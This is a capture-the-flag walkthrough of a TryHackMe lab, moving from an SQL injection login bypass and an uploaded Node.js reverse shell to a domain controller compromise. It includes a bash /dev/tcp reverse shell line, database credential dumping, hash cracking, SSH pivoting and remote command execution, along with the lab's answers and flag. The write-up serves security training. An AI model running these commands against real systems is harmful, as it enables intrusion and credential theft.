
This is a writeup of Dead Drop CTF challenge from Junior Penetration Tester Path on TryHackMe.
Description: *You have been engaged as a penetration tester for a security audit of **DeadDrop Ltd**, a document management company that provides file-sharing services to corporate clients. The company recently expanded its infrastructure and wants assurance that its systems are secure before onboarding a major new client.*
*Your point of entry is a web-facing file-sharing application. Behind it sits an internal corporate network that you have no direct access to. Your objective is clear: compromise the domain controller and retrieve the flag from the Administrator's desktop. How you get there is up to you.*

**In scope:**

- All services running on the lab machines
- Any credentials or hashes you discover along the way
- Pivoting from the DMZ into the internal network
- Active Directory enumeration and ACL-based attacks

There are five flags to grab.
First I downloaded dedicated vpn profile which is needed for this challenge, and connected to it with `sudo openvpn filename.ovpn`. I added `deaddrop.thm` to `/etc/hosts` and I was able to open a website.
But first I ran `nmap` scan of a webserver with `nmap -v -A -T4 -p- 192.168.11.200`.
The results:
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0d:f1:d3:01:c4:8b:54:be:54:c5:55:00:8a:f4:73:b4 (ECDSA)
|_  256 ee:52:5b:fa:63:5a:2f:c4:ba:00:42:a9:bc:1f:1a:57 (ED25519)
80/tcp open  http    Node.js Express framework
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
| http-title: DeadDrop - Login
|_Requested resource was /login
```

Only two ports open on a webserver, `22` and `80`.
I browsed to the website, and there was only login page. There was nothing in a source code, no `robots.txt`, simple directory brute forcing with `dirb` was fruitless.
On the login field I tried simple *SQLi* payload - `admin' --`, and it went through, and I landed as an admin user.

It was File Sharing Platform.
I used `.js` reverse shell payload - 
```
require('child_process').exec('bash -c "bash -i >& /dev/tcp/192.168.21.28/4444 0>&1"');
``` 
and created `script.js` on my machine, and uploaded it to the file sharing platform. I set up listener - `nc -lvnp 4444` and triggered revshell with preview functionality on the website.

I landed on the machine as a `node` user in `/opt/app` directory. After running `ls` command in this directory, I noticed `package.json` file, and straight away looked into it.
This is it's content:
```
cat package.json
{
  "name": "deaddrop",
  "version": "1.0.0",
  "description": "DeadDrop file sharing application",
  "main": "app.js",
  "scripts": {
    "start": "node app.js"
  },
  "dependencies": {
    "better-sqlite3": "^9.4.3",
    "express": "^4.18.2",
    "express-session": "^1.17.3",
    "multer": "^1.4.5-lts.1",
    "ejs": "^3.1.9"
  }
}
```
The most important information gathered from it, is what database app is running - `better-sqlite3`.
There is also `db` directory where I found `deaddrop.db`. So, I proceed to drop tables and it's content:
- `node -e "const Database=require('better-sqlite3'); const db=new Database('./db/deaddrop.db'); console.log(db.prepare(\"SELECT name FROM sqlite_master WHERE type='table'\").all());"` - There are two tables named: `users` and `sqlite_sequence`.
- `node -e "const Database=require('better-sqlite3'); const db=new Database('./db/deaddrop.db'); const tables=db.prepare(\"SELECT name FROM sqlite_master WHERE type='table'\").all().map(x=>x.name); for (const t of tables){ console.log('\n### '+t); console.log(db.prepare('SELECT * FROM '+t).all()); }"` - Dumped two tables, where were passwords to two accounts: `amdin` and `svc-backup`.

The credentials I found:
```
[
  { id: 1, username: 'admin', password: 'SuperSecretAdm1n!' },
  { id: 2, username: 'svc-backup', password: 'BackupAgent2024' }
]
```

Those credentials, unfortunately doesn't grant access to SSH, so I needed to step back and look for something else.
In the `backup` directory, I found `shadow.bak` - backup file.
When I looked into it, I  saw something that looks like password hash:
```
cat backup/shadow.bak
svc-drop:$6$f1331af25300c7f3$7twueSf8eUyvgYnPWElPYpspGgBuYJ.TMGrPZ2OBC6pGq18ZGkkPke9S0tRlQ3EpiRLWEqhgnqkh2BOHfdCCH0:19700:0:99999:7:::
```

So, I checked with hashcat what has type it is, with command: `hashcat '$6$f1331af25300c7f3$7twueSf8eUyvgYnPWElPYpspGgBuYJ.TMGrPZ2OBC6pGq18ZGkkPke9S0tRlQ3EpiRLWEqhgnqkh2BOHfdCCH0' --identify`
and it told me that this is `sha512crypt`.
I created a file, and proceeded to crack it.
After a few minutes I cracked the hash, and got credentials: `svc-drop:dropsofjupiter`
`
Next thing, I tried to SSH into the machine with them and it worked!

**What password grants you SSH access to the web server?**

**Answer: dropsofjupiter**

In the `/home/svc-drop/backup` I found a mobile app. So, I pulled it over scp: `scp svc-drop@192.168.11.200:/home/svc-drop/backup/deaddrop-mobile.apk .`

When I got an app on my machine I used jadx tool to decompile it.
`jadx-gui deaddrop-mobile.apk`
Inside of it I *Search* feature to search for keywords like *username*, *password*, *credentials*. And I found some in *Source code* `com/deaddrop.mobile/Config`.

```
DEFAULT_PASSWORD = "DropsOfJupiter2026!";  
DEFAULT_USERNAME = "j.harris";
```

**What credentials does the company's internal mobile application contain? (Format: `username:password`)**

**Answer: j.harris:DropsOfJupiter2026!**

After discovering second pair of credentials, I tried to authenticate with them to the *Domain Controller*, but I couldn't do it, because according to the network diagram, my initial access was through DMZ web server. And the *DC* was part of the internal LAN.

Since I already had SSH access to the webserver as a `svc-drop` I used it as a pivot point by creating a socks proxy:
`ssh -N -D 9050 svc-drop@192.168.11.200`
I left it in a open terminal on my kali.

First I scanned DC with nmap for open ports like 445, 389, 88, 135, 139. I used `proxychains` to route internal traffic to my machine.
`proxychains nmap -sT -Pn -p 445,389,88,135,139 192.168.11.100`

The results:
```
PORT    STATE    SERVICE
88/tcp  filtered kerberos-sec
135/tcp filtered msrpc
139/tcp filtered netbios-ssn
389/tcp filtered ldap
445/tcp filtered microsoft-ds
```

I also tested if credentials were valid with `nxc` tool:
`proxychains nxc smb 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!'`

The results:
```
SMB         192.168.11.100  445    DEADDROP-DC      [*] Windows 10 / Server 2019 Build 17763 x64 (name:DEADDROP-DC) (domain:deaddrop.loc) (signing:True) (SMBv1:None) (Null Auth:True)

SMB         192.168.11.100  445    DEADDROP-DC      [+] deaddrop.loc\j.harris:DropsOfJupiter2026! (Pwn3d!)
```

This tells me that `j.harris` is legitimate user, and `Pwn3d` means that he might have local admin access.

Next, I enumerated shares:
`proxychains nxc smb 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!' --shares`

There are four shares that I, as `j.harris` have write and read access: `ADMIN`, `C`, `NETLOGON`, and `SYSVOL`.

I also tried command execution on the server:
`proxychains nxc smb 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!' -x whoami`

And it worked.

I also ran command: `proxychains nxc smb 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!' -x "whoami /groups"`, to check out to which security groups user `j.harris` belongs.
In the output I found out that he belongs to two groups: `DEADDROP\Domain Admins` and `DEADDROP\ITSupport-Admins`.

To find answer for next question: What Active Directory permission does your domain account hold that can be abused for privilege escalation?
I ran `proxychains bloodhound-python -u j.harris -p 'DropsOfJupiter2026!' -d deaddrop.loc -ns 192.168.11.100 -dc DEADDROP-DC.deaddrop.loc -c All --dns-tcp`

The `bloodhound-python` collected most of AD data and created JSON files in current directory.

Then I started bloodhound - `bloodhound-start`, once bloodhound UI opened, I logged in, and I imported files.
Next I went to *Pathfinding* section, and searched for `j.harris` user in *Start Node*, and in the *Destination Node* I searched for *DOMAIN ADMINS*. There I found out that AD permission that I can abuse for privilege escalation is `AddMember`.

**What Active Directory permission does your domain account hold that can be abused for privilege escalation?**

**Answer: AddMember**

Next I went to *Search* section, I type `j.harris`, and from there on the right side of the screen, I expanded *Member Of* section. From there I found out that I can escalate my privileges from `ITSUPPORT-ADMIN` to `DOMAIN ADMINS`.

**What is the name of the group you target to escalate to Domain Admin?**

**ANSWER: ITSupport-Admins**

I went back to console and ran: `proxychains nxc smb 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!' -x "dir C:\Users\Administrator\Desktop"`

Inside of `C:\Users\Administrators\Desktop` directory was `flag.txt` file. So, I simply read it with:

`proxychains nxc smb 192.168.11.100 -u j.harris -p 'DropsOfJupiter2026!' -x "type C:\Users\Administrator\Desktop\flag.txt"`

**What is the flag on the Domain Controller?**

**Answer: THM{d34d_dr0p_d0m41n_pwn3d}**




